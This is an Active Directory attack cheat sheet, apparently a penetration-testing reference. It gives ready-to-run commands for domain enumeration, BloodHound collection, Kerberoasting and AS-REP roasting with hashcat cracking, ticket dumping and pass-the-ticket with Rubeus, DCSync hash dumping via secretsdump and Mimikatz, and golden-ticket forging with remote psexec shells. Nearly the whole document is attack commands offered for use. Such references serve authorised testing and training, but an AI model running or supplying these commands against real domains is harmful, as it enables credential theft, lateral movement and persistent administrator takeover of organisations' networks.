# Active Directory

## Initial Enumeration

```powershell
# Domain info
[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()

# PowerView
Import-Module .\PowerView.ps1
Get-Domain
Get-DomainController
Get-DomainUser | select samaccountname, description
Get-DomainComputer | select name, operatingsystem
Get-DomainGroup | select name
Get-DomainGroupMember "Domain Admins"
```

```bash
# From Linux with credentials
enum4linux -a -u <user> -p <pass> <dc-ip>
ldapdomaindump <dc-ip> -u '<domain>\<user>' -p '<pass>'
bloodhound-python -u <user> -p <pass> -d <domain> -ns <dc-ip> -c all
```

---

## BloodHound

```bash
# Collect data (from Linux)
bloodhound-python -u <user> -p <pass> -d <domain> -ns <dc-ip> -c all

# Collect data (from Windows)
.\SharpHound.exe -c all
.\SharpHound.exe -c all --zipfilename loot.zip

# Upload ZIP to BloodHound GUI
# Key queries:
# - Find Shortest Paths to Domain Admins
# - Find Principals with DCSync Rights
# - Find Computers where Domain Users are Local Admin
```

---

## Kerberoasting

```bash
# Get SPNs and request tickets (Linux)
GetUserSPNs.py <domain>/<user>:<pass> -dc-ip <dc-ip> -request

# From Windows (PowerView)
Get-DomainUser -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv hashes.csv

# Crack with hashcat
hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt
```

---

## AS-REP Roasting

```bash
# Find users with Kerberos pre-auth disabled (Linux)
GetNPUsers.py <domain>/ -usersfile users.txt -dc-ip <dc-ip> -no-pass -format hashcat

# From Windows (PowerView)
Get-DomainUser -PreauthNotRequired | select samaccountname

# Crack
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
```

---

## Pass-the-Ticket

```bash
# Dump tickets
.\Rubeus.exe dump /nowrap

# Import ticket (Windows)
.\Rubeus.exe ptt /ticket:<base64>

# Pass-the-Ticket (Linux)
export KRB5CCNAME=<ticket.ccache>
psexec.py -k -no-pass <domain>/<user>@<target>
```

---

## DCSync

```bash
# Requires: Domain Admin, or Replication rights (GetChangesAll)
secretsdump.py <domain>/<user>:<pass>@<dc-ip>

# Dump specific user
secretsdump.py <domain>/<user>:<pass>@<dc-ip> -just-dc-user krbtgt

# From Windows (Mimikatz)
lsadump::dcsync /domain:<domain> /user:Administrator
```

---

## Golden Ticket

```bash
# Requirements: krbtgt NTLM hash, domain SID
# Get krbtgt hash via DCSync, get SID:
lookupsid.py <domain>/<user>:<pass>@<dc-ip>

# Create golden ticket (Mimikatz)
kerberos::golden /user:Administrator /domain:<domain> /sid:<sid> /krbtgt:<hash> /ptt

# Create with impacket
ticketer.py -nthash <krbtgt-hash> -domain-sid <sid> -domain <domain> Administrator
export KRB5CCNAME=Administrator.ccache
psexec.py -k -no-pass <domain>/Administrator@<dc-ip>
```

---

## Common Attacks Summary

| Attack | Requires | Impact |
|--------|----------|--------|
| Kerberoasting | Valid domain user | Service account creds |
| AS-REP Roasting | No pre-auth users | User creds |
| Pass-the-Hash | NTLM hash | Lateral movement |
| Pass-the-Ticket | TGT/TGS | Impersonation |
| DCSync | Replication rights | All hashes |
| Golden Ticket | krbtgt hash | Persistent DA access |
